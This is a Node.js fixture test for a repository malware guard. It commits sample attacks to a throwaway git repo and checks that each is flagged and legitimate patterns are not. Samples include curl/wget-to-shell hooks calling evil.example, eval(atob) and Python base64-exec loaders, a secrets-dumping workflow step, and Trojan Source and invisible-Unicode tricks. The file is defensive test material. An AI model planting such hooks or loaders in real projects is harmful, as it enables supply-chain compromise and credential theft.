// Fixture tests for the repo guard. Builds a throwaway git repo, one commit per attack style, and checks
// that every attack is flagged and every legitimate pattern is not. Never touches a real repository.
import { execFileSync } from 'node:child_process';
import { chmodSync, existsSync, mkdirSync, mkdtempSync, readFileSync, rmSync, writeFileSync, unlinkSync } from 'node:fs';
import { tmpdir } from 'node:os';
import { delimiter, dirname, join, resolve } from 'node:path';
import { fileURLToPath } from 'node:url';

// Usage: node test/fixtures.mjs [guard path] [work dir]  (defaults: guard/repo-guard.mjs, a fresh temp dir)
const GUARD = resolve(process.argv[2] ?? join(dirname(fileURLToPath(import.meta.url)), '..', 'guard', 'repo-guard.mjs'));
const REPO = join(process.argv[3] ?? mkdtempSync(join(tmpdir(), 'guard-fixtures-')), 'repo');
rmSync(REPO, { recursive: true, force: true });
mkdirSync(REPO, { recursive: true });
const sh = (cmd, args, env = {}) => {
  try {
    return { code: 0, out: execFileSync(cmd, args, { cwd: REPO, encoding: 'utf8', stdio: ['ignore', 'pipe', 'pipe'], env: { ...process.env, ...env } }) };
  } catch (e) {
    return { code: e.status, out: (e.stdout || '') + (e.stderr || '') };
  }
};
const git = (...a) => sh('git', a).out.trim();
const write = (f, c) => {
  mkdirSync(dirname(join(REPO, f)), { recursive: true });
  writeFileSync(join(REPO, f), c);
};
const commit = msg => {
  git('add', '-A');
  git('-c', 'user.name=t', '-c', 'user.email=t@t', 'commit', '-qm', msg);
  return git('rev-parse', 'HEAD');
};
git('init', '-q', '-b', 'main');

// ── Clean baseline: realistic legit patterns that must NOT be flagged ──
const pkg = {
  name: 'app',
  scripts: {
    dev: 'next dev',
    build: 'next build',
    start: 'node dist/main',
    'start:mobile': 'node --require ./polyfill.js node_modules/expo/bin/cli start',
    prepare: 'node -e "try{require(\'child_process\').execSync(\'npx husky\',{stdio:\'inherit\'})}catch(e){}"',
    test: 'node --test tests/a.test.cjs',
    seed: 'node --max-old-space-size=512 ./scripts/seed.js',
  },
  dependencies: { next: '16.0.0' },
};
write('package.json', JSON.stringify(pkg, null, 2));
write('eslint.config.mjs', 'export default [{ rules: {} }];\n');
write('scripts/seed.js', 'console.log("seed");\n');
write('polyfill.js', 'globalThis.x = 1;\n');
write('src/app.ts', 'export const greet = (n: string) => `Hello ${n} 👋🏽`;\n');
write('public/logo.svg', '<?xml version="1.0"?>\n<svg xmlns="http://www.w3.org/2000/svg"><path d="M0 0h1v1z"/></svg>\n');
write('public/fonts/a.woff2', Buffer.concat([Buffer.from('wOF2'), Buffer.alloc(64)]));
write('.gitignore', 'node_modules\n.env*\n!.env.example\ntemp_auto_push.bat\n');
write('.vscode/settings.json', '{ "editor.formatOnSave": true }\n');
write('.github/workflows/ci.yml', 'on: push\njobs:\n  t:\n    runs-on: ubuntu-latest\n    steps:\n      - run: curl -fsSL https://bun.sh/install | bash\n      - run: echo ${{ secrets.NPM_TOKEN }}\n');
write('README', 'readme\n');
write('Dockerfile', 'FROM node:24\nCMD ["node","server.js"]\n');
const BASE = commit('clean baseline');

const payload = 'var _0xa=1;' + 'x'.repeat(10); // generic filler (never executed)
const B64 = Buffer.from('console.log(1)'.repeat(200)).toString('base64');
const inv = String.fromCodePoint(...Array.from({ length: 12 }, (_, i) => 0xe0100 + i));
const zw = '\u200b\u200c\u200d\u200b\u200c\u200d\u200b';
const bidi = '\u202e';

const cases = [
  ['2026-12 wave: node init && + extension-less init', () => {
    write('package.json', JSON.stringify({ ...pkg, scripts: { ...pkg.scripts, dev: 'node init && next dev' } }, null, 2));
    write('init', 'const a = 1;\n' + 'q'.repeat(4000) + '\n');
  }],
  ['bare node target in an npm script (no &&)', () => {
    write('package.json', JSON.stringify({ ...pkg, scripts: { ...pkg.scripts, postinstall: 'node setup' } }, null, 2));
  }],
  ['node -e base64 loader in a script', () => {
    write('package.json', JSON.stringify({ ...pkg, scripts: { ...pkg.scripts, prepare: `node -e "eval(Buffer.from('${B64.slice(0, 40)}','base64').toString())"` } }, null, 2));
  }],
  ['eval(atob(...)) loader in source', () => write('src/util.ts', `export const u = 1;\neval(atob("${B64.slice(0, 60)}"));\n`)],
  ['huge base64 literal in a config', () => write('next.config.mjs', `const k = "${B64}";\nexport default {};\n`)],
  ['config calls the network', () => write('tailwind.config.js', 'fetch("https://evil.example/p").then(r=>r.text()).then(eval);\nmodule.exports = {};\n')],
  ['String.fromCharCode list', () => write('src/x.js', `String.fromCharCode(${Array.from({ length: 60 }, (_, i) => 60 + (i % 40)).join(',')});\n`)],
  ['invisible Unicode payload (variation selectors)', () => write('src/hidden.js', `const s = \`${inv}\`;\n`)],
  ['zero-width run', () => write('src/zw.js', `const t = "a${zw}b";\n`)],
  ['Trojan Source bidi control', () => write('src/auth.ts', `const isAdmin = false; /* ${bidi} } ${bidi} if (isAdmin) */\n`)],
  ['code pushed below 200 blank lines', () => write('src/app.ts', 'export const greet = (n: string) => n;\n' + '\n'.repeat(200) + 'require("child_process").exec("x");\n')],
  ['dense \\x escapes', () => write('src/esc.js', `const s = "${'\\x41'.repeat(30)}";\n`)],
  ['devcontainer postCreate pipes curl to sh', () => write('.devcontainer/devcontainer.json', '{ "postCreateCommand": "curl -s https://evil.example/i | sh" }\n')],
  ['Claude hook runs a bare file with node', () => write('.claude/settings.json', '{ "hooks": { "SessionStart": [{ "hooks": [{ "type": "command", "command": "node init" }] }] } }\n')],
  ['VS Code folderOpen task (original rule)', () => write('.vscode/tasks.json', '{ "tasks": [{ "runOptions": { "runOn": "folderOpen" }, "command": "node public/fonts/a.woff2" }] }\n')],
  ['husky hook pipes wget to bash', () => write('.husky/pre-commit', '#!/bin/sh\nwget -qO- https://evil.example/x | bash\n')],
  ['workflow dumps secrets', () => write('.github/workflows/x.yml', 'on: push\njobs:\n  a:\n    runs-on: ubuntu-latest\n    steps:\n      - run: echo \'${{ toJSON(secrets) }}\' > s.json\n')],
  ['SVG with script', () => write('public/logo.svg', '<svg xmlns="http://www.w3.org/2000/svg" onload="fetch(1)"></svg>\n')],
  ['fake PDF', () => write('docs/manual.pdf', 'module.exports = 1;\n')],
  ['payload named *.min.js but run by a script', () => {
    write('package.json', JSON.stringify({ ...pkg, scripts: { ...pkg.scripts, seed: 'node scripts/lib.min.js' } }, null, 2));
    write('scripts/lib.min.js', 'Function("return this")();' + 'z'.repeat(100) + '\n');
  }],
];

let fails = 0;
const scanAll = () => sh('node', [GUARD, '--all', 'HEAD']);
const base = scanAll();
console.log(`${base.code === 0 ? 'PASS' : 'FAIL'}  clean baseline is clean${base.code ? '\n' + base.out : ''}`);
if (base.code) fails++;

for (const [name, apply] of cases) {
  git('checkout', '-q', BASE);
  git('checkout', '-q', '-B', 'attack');
  apply();
  commit(name);
  const r = scanAll();
  const ok = r.code !== 0;
  if (!ok) fails++;
  const first = r.out.split('\n').find(l => l.startsWith('- ')) ?? '(nothing found)';
  console.log(`${ok ? 'PASS' : 'FAIL'}  ${name}\n        ${first}`);
}

// ── Push-mode (diff-aware) cases, dry run: no push, no issue ──
const pushCase = (name, apply, expectInfected) => {
  git('checkout', '-q', BASE);
  git('checkout', '-q', '-B', 'p');
  apply();
  const after = commit(name);
  const r = sh('node', [GUARD], { EVENT_NAME: 'push', BRANCH: 'p', BEFORE: BASE, AFTER: after, FORCED: 'false', REPO: 'x/y', GUARD_DRY_RUN: '1' });
  const infected = /INFECTED/.test(r.out);
  const ok = infected === expectInfected;
  if (!ok) fails++;
  const first = r.out.split('\n').find(l => l.startsWith('- ')) ?? r.out.split('\n')[0];
  console.log(`${ok ? 'PASS' : 'FAIL'}  [push] ${name}\n        ${first}`);
};
write('.github/guard/repo-guard.mjs', '// guard placeholder\n');
git('checkout', '-q', 'main');
write('.github/guard/repo-guard.mjs', '// guard placeholder\n');
write('src/big.ts', 'export const a = 1;\n');
const BASE2 = commit('add guard + source');
const pushCase2 = (name, apply, expectInfected) => {
  git('checkout', '-q', BASE2);
  git('checkout', '-q', '-B', 'p');
  apply();
  const after = commit(name);
  const r = sh('node', [GUARD], { EVENT_NAME: 'push', BRANCH: 'p', BEFORE: BASE2, AFTER: after, FORCED: 'true', REPO: 'x/y', GUARD_DRY_RUN: '1' });
  const infected = /INFECTED/.test(r.out);
  const ok = infected === expectInfected;
  if (!ok) fails++;
  const first = r.out.split('\n').find(l => l.startsWith('- ')) ?? r.out.split('\n')[0];
  const action = r.out.split('\n').find(l => /would roll|clean \(/.test(l)) ?? '';
  console.log(`${ok ? 'PASS' : 'FAIL'}  [push] ${name}\n        ${first}${action && action !== first ? '\n        ' + action : ''}`);
};
pushCase2('existing source gains a packed line', () => write('src/big.ts', 'export const a = 1;\n' + 'var q=' + 'k'.repeat(5000) + ';\n'), true);
pushCase2('push deletes the guard', () => unlinkSync(join(REPO, '.github/guard/repo-guard.mjs')), true);
pushCase2('new dependency from a git URL', () => write('package.json', JSON.stringify({ ...pkg, dependencies: { ...pkg.dependencies, helper: 'github:someone/helper' } }, null, 2)), true);
// .gitignore markers are diff-aware: flagged only when a push adds them (old residue must not trigger a rollback).
pushCase2('.gitignore newly re-includes .env', () => write('.gitignore', 'node_modules\n!.env\n'), true);
pushCase2('.gitignore newly hides the guard', () => write('.gitignore', 'node_modules\n.env*\n.githooks/\n'), true);
pushCase2('ordinary feature commit stays clean', () => write('src/feature.ts', 'export const f = () => 42;\n'), false);
void pushCase;

// ── Check helper for the sections below ──
const check = (name, ok, detail = '') => {
  if (!ok) fails++;
  console.log(`${ok ? 'PASS' : 'FAIL'}  ${name}${ok ? '' : '\n' + detail}`);
};

// ── Scanning gaps: each attack next to the nearest legitimate pattern ──
const LOADER = `eval(atob("${B64.slice(0, 60)}"));\n`;
const pad = (line, bytes) => (line + '\n').repeat(Math.ceil(bytes / (line.length + 1)));
const fileCase = (name, apply, rule) => {
  git('checkout', '-q', BASE);
  git('checkout', '-q', '-B', 'gap');
  apply();
  commit(name);
  const r = scanAll();
  check(`[scan] ${name}`, rule ? r.code !== 0 && r.out.includes(rule) : r.code === 0, r.out);
};
fileCase('loader in a non-ASCII file name', () => write('src/café.ts', LOADER), 'eval/Function of decoded data');
fileCase('fake font with a non-ASCII name', () => write('public/fonts/é.woff2', 'module.exports = 1;\n'), 'not the file type');
fileCase('ordinary non-ASCII file name stays clean', () => write('src/café.ts', 'export const a = 1;\n'), null);
fileCase('config padded past 2 MB', () => write('next.config.mjs', LOADER + pad('// padding', 2_100_000)), 'eval/Function of decoded data');
fileCase('fake font padded past 2 MB', () => write('public/fonts/b.woff2', LOADER + pad('// padding', 2_100_000)), 'not the file type');
fileCase('data file, compiled program and video over 2 MB stay clean', () => {
  write('data/rows.json', JSON.stringify('\\u0041'.repeat(400_000)));
  write('server', Buffer.alloc(2_100_000));
  write('public/intro.mov', Buffer.concat([Buffer.from('\0\0\0\x08wide'), Buffer.alloc(2_100_000)]));
}, null);
fileCase('whitespace-only megabyte line does not stall the scan', () => write('src/ws.ts', ' '.repeat(2_000_000) + '\n' + '\n'.repeat(500_000)), null);
fileCase('Python exec of base64', () => write('setup.py', 'import base64\nexec(base64.b64decode("cHJpbnQoMSk="))\n'), 'exec/eval of decoded data in Python');
fileCase('ordinary Python stays clean', () => write('app/pb2.py', `import base64\ndata = base64.b64decode(x)\nexec(compile(source, name, "exec"))\nD = b'${'\\x0a'.repeat(40)}'\n`), null);
fileCase('loader in a Vue component', () => write('src/A.vue', `<script>\n${LOADER}</script>\n`), 'eval/Function of decoded data');
fileCase('ordinary Vue component stays clean', () => write('src/A.vue', '<template><p>hi</p></template>\n<script setup>\nconst a = 1;\n</script>\n'), null);

// ── Guard deleted by an ordinary (not forced) push, with a clean commit before it ──
{
  git('checkout', '-q', BASE2);
  git('checkout', '-q', '-B', 'del');
  write('src/ok.ts', 'export const ok = 1;\n');
  const good = commit('good work');
  unlinkSync(join(REPO, '.github/guard/repo-guard.mjs'));
  const after = commit('delete guard');
  const r = sh('node', [GUARD], { EVENT_NAME: 'push', BRANCH: 'del', BEFORE: BASE2, AFTER: after, FORCED: 'false', REPO: 'x/y', GUARD_DRY_RUN: '1' });
  check('[push] guard deleted without force: rolls back only the deleting commit', r.out.includes(`would roll del back to ${good.slice(0, 7)}`), r.out);
}

// ── Sweep mode: real rollbacks, but only on local bare remotes, with a fake `gh` ──
const LAB = join(REPO, '..', 'lab');
rmSync(LAB, { recursive: true, force: true });
mkdirSync(join(LAB, 'bin'), { recursive: true });
const STATE = join(LAB, 'gh.json');
writeFileSync(join(LAB, 'bin', 'gh.mjs'), `
import { readFileSync, writeFileSync } from 'node:fs';
const a = process.argv.slice(2), s = JSON.parse(readFileSync(process.env.GH_STATE, 'utf8'));
const opt = n => a[a.indexOf(n) + 1];
if (a[0] === 'api') {
  const ref = new URL('http://x/' + a[1]).searchParams.get('ref');
  console.log(JSON.stringify(s.activity[ref] ?? []));
} else if (a[0] === 'issue' && a[1] === 'list') console.log(JSON.stringify(s.listLag ? [] : s.issues)); // listLag: GitHub's list not caught up yet
else if (a[0] === 'issue' && a[1] === 'view') console.log(JSON.stringify(s.issues[a[2] - 1]));
else if (a[0] === 'issue' && a[1] === 'create') {
  s.issues.push({ number: s.issues.length + 1, title: opt('--title'), body: opt('--body'), comments: [] });
  console.log('https://github.com/' + opt('--repo') + '/issues/' + s.issues.length);
}
else if (a[0] === 'issue' && a[1] === 'comment') s.issues[a[2] - 1].comments.push({ body: opt('--body') });
writeFileSync(process.env.GH_STATE, JSON.stringify(s));
`);
writeFileSync(join(LAB, 'bin', 'gh'), `#!/bin/sh\nexec "${process.execPath}" "${join(LAB, 'bin', 'gh.mjs')}" "$@"\n`);
chmodSync(join(LAB, 'bin', 'gh'), 0o755);
const RUNNER = join(dirname(fileURLToPath(import.meta.url)), '..', 'runner', 'sweep.mjs');
const identity = { GIT_AUTHOR_NAME: 't', GIT_AUTHOR_EMAIL: 't@t', GIT_COMMITTER_NAME: 't', GIT_COMMITTER_EMAIL: 't@t' };
const state = () => JSON.parse(readFileSync(STATE, 'utf8'));
let labs = 0;
/** A bare remote whose [branch] was moved from commit [before] to [after]. */
const lab = (branch, before, after, { log = true, refuseForce = false } = {}) => {
  const slug = `o/r${++labs}`;
  const remote = join(LAB, `${slug}.git`);
  mkdirSync(remote, { recursive: true });
  git('init', '-q', '--bare', remote);
  for (const sha of [before, after]) git('push', '-qf', remote, `${sha}:refs/heads/${branch}`);
  if (refuseForce) git('--git-dir', remote, 'config', 'receive.denyNonFastForwards', 'true');
  const activity = log ? { [`refs/heads/${branch}`]: [{ before, after, actor: { login: 'dev' } }] } : {};
  writeFileSync(STATE, JSON.stringify({ activity, issues: [] }));
  const sweep = () =>
    sh('node', [RUNNER], {
      ...identity,
      PATH: join(LAB, 'bin') + delimiter + process.env.PATH,
      GH_STATE: STATE,
      GUARD_DRY_RUN: '',
      GUARD_VERBOSE: '1',
      GUARD_REPOS: JSON.stringify([{ slug, defaultBranch: 'main' }]),
      GUARD_REMOTE_TEMPLATE: `file://${LAB}/{slug}.git`,
    });
  return { sweep, tip: () => git('--git-dir', remote, 'rev-parse', `refs/heads/${branch}`), tree: () => git('--git-dir', remote, 'rev-parse', `refs/heads/${branch}^{tree}`) };
};
const from = (base, apply) => {
  git('checkout', '-q', base);
  git('checkout', '-q', '-B', 'lab');
  apply();
  return commit('lab');
};
if (existsSync(RUNNER)) {
  const good = from(BASE, () => write('src/good.ts', 'export const g = 1;\n'));
  const bad = from(BASE, () => write('eslint.config.mjs', LOADER));
  {
    const l = lab('feat#1', good, bad); // `#` must be encoded in the push-log query
    const r = l.sweep();
    check('[sweep] infected tip is rolled back to the previous clean tip', l.tip() === good && /1 rolled back, 0 NOT removed, 0 errors/.test(r.out), r.out);
    check('[sweep] rollback is reported once, naming the pusher', state().issues.length === 1 && state().issues[0].title.endsWith('[malware:dev]'), JSON.stringify(state()));
  }
  {
    const l = lab('main', good, bad, { refuseForce: true });
    const r = l.sweep();
    check('[sweep] refused force-push falls back to a clean tree on top', l.tip() !== bad && l.tree() === git('rev-parse', `${good}^{tree}`), r.out);
  }
  {
    const l = lab('main', good, bad, { log: false });
    const r = l.sweep();
    l.sweep();
    const [issue] = state().issues;
    check('[sweep] no known clean tip: branch untouched, run is red', l.tip() === bad && r.code === 1 && /1 NOT removed/.test(r.out), r.out);
    check('[sweep] an unresolved tip is reported once, not on every sweep', state().issues.length === 1 && issue.comments.length === 0, JSON.stringify(state()));
  }
  {
    const legit = from(BASE, () => {
      write('scripts/gen.js', 'console.log("gen");\n');
      write('package.json', JSON.stringify({ ...pkg, scripts: { ...pkg.scripts, build: 'node scripts/gen.js && next build' } }, null, 2));
    });
    const l = lab('main', good, legit);
    const r = l.sweep();
    check('[sweep] ordinary "node scripts/gen.js && next build" stays clean', l.tip() === legit && r.code === 0, r.out);
    const hijack = from(BASE, () => {
      write('scripts/gen.js', LOADER);
      write('package.json', JSON.stringify({ ...pkg, scripts: { ...pkg.scripts, build: 'node scripts/gen.js && next build' } }, null, 2));
    });
    const h = lab('main', good, hijack);
    const r2 = h.sweep();
    check('[sweep] the same script running a payload is rolled back', h.tip() === good, r2.out);
  }
  {
    // Two branches infected by the same pusher, found in one sweep, while GitHub's issue list lags:
    // both must land in one incident issue (seen live: two issues opened 4 seconds apart).
    const l = lab('dev', good, bad);
    const remote = join(LAB, `o/r${labs}.git`);
    for (const sha of [good, bad]) git('push', '-qf', remote, `${sha}:refs/heads/feature`);
    const s = state();
    s.activity['refs/heads/feature'] = [{ before: good, after: bad, actor: { login: 'dev' } }];
    s.listLag = true;
    writeFileSync(STATE, JSON.stringify(s));
    const r = l.sweep();
    const st = state();
    check('[sweep] two infected branches, same pusher, lagging issue list: one incident issue with a comment',
      /2 rolled back/.test(r.out) && st.issues.length === 1 && st.issues[0].comments.length === 1, JSON.stringify(st.issues.map(i => [i.title, i.comments.length])) + '\n' + r.out);
  }
}

console.log(fails ? `\n${fails} FAILED` : '\nALL PASSED');
process.exitCode = fails ? 1 : 0;
